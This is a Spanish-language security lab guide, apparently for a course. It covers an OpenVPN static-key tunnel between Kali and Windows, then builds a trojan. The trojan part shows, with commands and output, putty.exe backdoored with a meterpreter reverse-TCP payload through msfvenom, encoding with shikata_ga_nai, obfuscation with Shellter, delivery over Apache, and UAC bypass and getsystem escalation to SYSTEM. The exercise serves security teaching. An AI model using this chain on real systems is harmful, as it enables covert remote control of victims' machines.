# Info

## Parte 1

**OpenVPN**

Se implementará la siguiente arquitectura
- OpenVPN - Centos: 10.0.0.1
- OpenVPN - Windows: 10.0.0.2

Agregar una segunda interfaz a la máquina Kali
- Conectado: Red Interna
- Nombre: intnet

Inicie su máquina Kali con la interfaz de red en modo RedNAT

Configure la interfaz de red
- `ifconfig eth1 10.0.0.1 netmask 255.255.255.0 up`

```
ifconfig

eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.0.2.125  netmask 255.255.255.0  broadcast 10.0.2.255
        ether 08:00:27:b2:21:24  txqueuelen 1000  (Ethernet)
```

Inicie su máquina Windows con la interfaz de red en modo RedNAT y agregue la segunda interfaz

Baje la aplicación OpenVPN para Windows desde el [Sitio Oficial](https://openvpn.net/community/)

Instale la aplicación

Conéctese desde el Kali vía RDP a la máquina Windows
- `rdesktop 10.0.2.63`

Cree un archivo de configuración de OpenVPN en su máquina Kali
```
dev tun

ifconfig 10.0.0.1 10.0.0.2

secret preshared.key
```

Genere la llave compartida con el siguiente comando
```
openvpn --config openvpn.conf
```

Confirme que tiene creada la interfaz tun0
```
ifconfig tun0

tun0: flags=4305<UP,POINTOPOINT,RUNNING,NOARP,MULTICAST>  mtu 1500
        inet 10.0.0.1  netmask 255.255.255.255  broadcast 10.0.0.2
```

Cree el archivo de configuración en el siguiente directorio
```
dev tun

ifconfig 10.0.0.2 10.0.0.1

secret preshared.key

remote 10.0.2.125
```

Inicie un ping hacia la interfaz interna de su máquina Kali
```
ping 10.0.0.1 -t

Haciendo ping a 10.0.0.1 con 32 bytes de datos:
Tiempo de espera agotado para esta solicitud
Tiempo de espera agotado para esta solicitud
```

Copie la llave compartida a su máquina Windows usando la conexión RDP
```
cat preshared.key
#
# 2048 bits OpenVPN static key
#
----BEGIN OpenVPN Static Key V1-----
32XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXxX
...
```

Inicie la conexión VPN
- Selecciona `config.ovpn` y ejecutalo con la opcion "Start OpenVPN on this config file"

Comprueba que la conexión esta iniciada

Revise la conexión ICMP
```
Tiempo de espera agotado para esta solicitud.
Tiempo de espera agotado para esta solicitud.
Tiempo de espera agotado para esta solicitud.
Tiempo de espera agotado para esta solicitud.
Tiempo de espera agotado para esta solicitud.
Respuesta desde 10.0.0.1: bytes=32 tiempo=1ms TTL=64
Respuesta desde 10.0.0.1: bytes=32 tiempo=2ms TTL=64
Respuesta desde 10.0.0.1: bytes=32 tiempo=1ms TTL=64
Respuesta desde 10.0.0.1: bytes=32 tiempo=2ms TTL=64
```

Levante un servidor SSH en su maquina Kali
```
service ssh start
```

Conéctese desde su máquina Windows al servicio SSH a la dirección IP interna
```
login as: root
root@10.0.0.1's password:
Linux Kali
...
root@kali:~#
```

Visualice el tráfico a través de Wireshark: filtro `openvpn`
```
Time         Source      Destination   Protocol  Lenght   Info
31.61707...  10.0.2.112  10.0.2.125    OpenVPN   190      MessageType: P_CONTROL
31.61707...  10.0.2.125  10.0.2.112    OpenVPN   190      MessageType: P_CONTROL
31.61707...  10.0.2.112  10.0.2.125    OpenVPN   190      MessageType: Unknown
31.61707...  10.0.2.125  10.0.2.112    OpenVPN   190      MessageType: Unknown
```

## Parte 2

**Creación de troyano**

Levante su servidor Kali con la interfaz de red en modo Red NAT
- Conectado a: Red NAT
- Nombre: NatNetwork

Conéctese a [Putty](https://www.chiark.greenend.org.uk/~sgtatham/putty/latest.html) y baje la aplicación “putty.exe” en su servidor Kali

Vaya al directorio donde bajo la aplicación
```
root@kali:~# cd Downloads/
root@kali:~/Downloads# ls -l
total 520
-rw-r--r-- 1 root root 531368 Oct 24 19:15 putty.exe
```

Ejecute el siguiente comando para la creación del virus (`lhost` es la IP de Kali)
```
root@kali:~/Downloads# msfvenom -p windows/meterpreter/reverse_tcp -k lhost=<Kali_IP> -x putty.exe -f exe -o virus.exe

No platform was selected, choosing Msf::Module::Platform::Windows from the payload
No Arch selected, selecting Arch: x86 from the payload
No encoder or badchars specified, outputting raw payload
Payload size: 333 bytes
Saved as: virus.exe

root@kali:~/Downloads# ls -l
total 1052
-rw-r--r-- 1 root root 531368 Oct 24 19:15 putty.exe
-rw-r--r-- 1 root root 541184 Oct 24 19:19 virus.exe
```

Realice el análisis con la aplicación [virustotal](https://www.virustotal.com/gui/home/upload) para validar cuantas aplicaciones de AV lo detectan
- SHA256: `e25b509f2d9713aff8cde649930043224d0495e0b6f656cfb30cc3abdb4d695d`
- File Name: `virus.exe`
- Detection ratio: `36/56`

Cree el directorio mostrado en la figura y copie el archivo de virus en él
```
mkdir /var/www/html/share

cp virus.exe /var/www/html/share/
```

Levante los servicios de apache y ssh en su servidor Kali
```
service apache2 start

service ssh start
```

Levante su máquina Windows 7 con la interfaz de red en modo Red NAT y desde un browser conéctese al servidor web de su Kali

Baje el archivo “virus.exe” y cópielo a su disco local

Levante la aplicación Metasploit en su servidor Kali con el comando
```
msfconsole

msf>
```

Cargue el “exploit” mostrado en la figura
```
use exploit/multi/handler
```

Cargue el “payload” mostrado en la figura y configure la dirección IP de su servidor Kali
```
set payload windows/meterpreter/reverse_tcp

set lhost 10.0.2.31
```

Ejecute el exploit
```
exploit

[*] Started reverse TCP handler on 10.0.2.31:4444
[*] Starting the payload handler...
```

En la maquina Windows ejecute la aplicación RegShot provista por su profesor y seleccione la opción de “1er. Foto”

Ejecute el virus en su máquina Windows

Confirme en su servidor Kali que se realizó la conexión del payload “meterpreter”
```
[*] Sending stage (957487 bytes) to 10.0.2.18
[*] Meterpreter session 1 opened (10.0.2.31:4444 -> 10.0.2.18:49472) at 2016-10-24 19:56:16 +0000

meterpreter > 
```

En maquina Windows obtenga la 2da foto con la aplicación RegShot y luego seleccione la opción comparar

Revise los cambios introducidos por el virus
```
Regshot 1.9.0 x64 unicode
Comentarios:
Fecha y Hora: 2016/10/24 19:57:51  , 2016/10/24 19:58:11
Computador:DUOCUC-PC , DUOCUC-PC
Usuario: DuocUC , DuocUC

------------------------
Valores modificados: 4
------------------------
```

Baje e instale la aplicación ESET SysInspector provista por su profesor

Revise los procesos en ejecución

Revise las conexiones de red

Genere nuevamente el malware con codificación siguiendo el ejemplo
```
msfvenom -p windows/meterpreter/reverse_tcp -k lhost={IP_KALI} -x putty.exe -f exe -e x86/shikata_ga_nai -i 25 -x /usr/share/windows-binaries/plink.exe -o virus2.exe
```

**Ofuscación de malware con shellter**

Levante su máquina Kali con la interfaz de red en modo Red NAT

Configure el teclado en español-latinoamericano
```
setxkbmap -layout latam
```

Instale la arquitectura i386 en su máquina Kali
```
dpkg --add-architecture i386
```

Confirme la instalación con el siguiente comando
```
dpkg --print-foreign-architectures

i386
```

Realice la actualización del repositorio
```
apt-get update
```

Instale la aplicación wine32 para ejecutar aplicaciones Windows en Kali Linux
```
apt-get install wine32
```

Baje la aplicación [shellter](https://www.shellterproject.com/download/) a su servidor Kali

Baje la aplicación putty de 32 bits en su servidor Kali

Descomprima la aplicación shellter
```
unzip shellter.zip
```

Ejecute la aplicación shellter con el siguiente comando
```
wine shellter.exe
```

Selecciona el modo Automatico
```
(A)
```

Habilitamos el modo “stealth” y elegimos el payload
```
(y)
```

Configuramos los parámetros del payload (`1` = `Meterpreter_Reverse_TCP`)
```
1

SET LHOST: 192.168.0.161

SET LPORT: 4455
```

Configuramos el exploit en Kali
```
msfconsole

use exploit/multi/handler

set payload windows/meterpreter/reverse_tcp

set lhost 10.0.2.40
```

Ejecute el exploit
```
exploit
```

Ejecute el malware en la máquina víctima

Confirme que tiene la sesión activa de meterpreter
```
meterpreter > sysinfo

Computer        : DESKTOP-DURA380
OS              : Windows 10 (10.0 Build 14393)
Architecture    : x64
System Language : es_CL
Meterpreter     : x86/windows

meterpreter > getuid

Server username: DESKTOP-DURA380\Victima
```

Deje la sesión corriendo en segundo plano
```
meterpreter > background
[*] Backgrounding session 1...
msf6 exploit(multi/handler) > sessions

Active sessions
===============

  Id  Name  Type                     Information
  --  ----  ----                     -----------
  1         meterpreter x86/windows  DESKTOP-DURA380\Victima @ DESKTOP-DURA380
```

Cargue el módulo de post-explotación para escalamiento de privilegios
```
use post/multi/recon/local_exploit_suggester
```

Configure la sesión de meterpreter activa y ejecute el exploit
```
set session 1

exploit
```

Seleccionamos uno y seleccionamos la sesion
```
use exploit/windows/local/bypassuac_eventvwr

set session 1
```

Ejecutamos el exploit
```
exploit
```

Obtenemos la evidencia del usuario
```
meterpreter > sysinfo

Computer        : DESKTOP-DURA380
OS              : Windows 10 (10.0 Build 14393)
Architecture    : x64
System Language : es_CL
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x86/windows

meterpreter > getuid

Server username: DESKTOP-DURA380\Victima
```

Realizamos el escalamiento de privilegios
```
getsystem

... got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).

getuid

Server username: NT AUTHORITY\SYSTEM
```

